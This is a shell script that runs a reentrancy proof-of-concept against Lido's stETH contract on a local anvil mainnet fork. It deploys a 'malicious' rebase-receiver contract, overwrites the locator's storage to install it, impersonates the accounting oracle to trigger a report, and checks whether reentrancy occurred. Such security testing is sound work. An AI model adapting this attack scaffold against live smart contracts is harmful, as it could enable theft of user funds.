#!/bin/bash

set -e

cd "$(dirname "$0")/../.."

LIDO_STETH="0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84"
LIDO_LOCATOR="0xC1d0b3DE6792Bf6b4b37EccdcC24e45978Cfd2Eb"
MAINNET_RPC="${MAINNET_RPC:-https://eth.llamarpc.com}"
FORK_PORT="8546"
FORK_RPC="http://127.0.0.1:$FORK_PORT"
PRIVATE_KEY="0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"

if ! pgrep -f "anvil.*--port $FORK_PORT" > /dev/null; then
    anvil --fork-url $MAINNET_RPC --port $FORK_PORT > /tmp/anvil_reentrancy_fork.log 2>&1 &
    sleep 5
fi

cast call $LIDO_STETH "getTotalPooledEther()" --rpc-url $FORK_RPC

cast call $LIDO_STETH "getTotalShares()" --rpc-url $FORK_RPC

BYTECODE=$(forge inspect contracts/MaliciousPostTokenRebaseReceiver.sol:MaliciousPostTokenRebaseReceiver bytecode)
ARGS=$(cast abi-encode "constructor(address)" $LIDO_STETH)
MALICIOUS_OUTPUT=$(cast send --rpc-url $FORK_RPC --private-key $PRIVATE_KEY --create "${BYTECODE}${ARGS:2}")
MALICIOUS=$(echo "$MALICIOUS_OUTPUT" | grep "contractAddress" | awk '{print $2}')

cast call $MALICIOUS "reentrancyCount()" --rpc-url $FORK_RPC

ACCOUNTING_ORACLE=$(cast call $LIDO_LOCATOR "accountingOracle()(address)" --rpc-url $FORK_RPC)

POST_RECEIVER_SLOT="0x0000000000000000000000000000000000000000000000000000000000000006"
MALICIOUS_PADDED=$(cast to-bytes32 $MALICIOUS)

cast rpc anvil_setStorageAt $LIDO_LOCATOR $POST_RECEIVER_SLOT $MALICIOUS_PADDED --rpc-url $FORK_RPC

cast call $LIDO_LOCATOR "postTokenRebaseReceiver()(address)" --rpc-url $FORK_RPC

cast rpc anvil_impersonateAccount $ACCOUNTING_ORACLE --rpc-url $FORK_RPC

cast rpc anvil_setBalance $ACCOUNTING_ORACLE 0x56BC75E2D63100000 --rpc-url $FORK_RPC

BLOCK_TIMESTAMP=$(cast block latest --rpc-url $FORK_RPC --json | grep -o '"timestamp":"[^"]*"' | cut -d'"' -f4)

cast send $LIDO_STETH "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256[],uint256)" $BLOCK_TIMESTAMP 86400 0 8645215876119150636182405 0 0 0 "[]" 0 --rpc-url $FORK_RPC --from $ACCOUNTING_ORACLE --unlocked --gas-limit 30000000

cast call $MALICIOUS "reentrancyCount()" --rpc-url $FORK_RPC

cast call $MALICIOUS "attacked()" --rpc-url $FORK_RPC

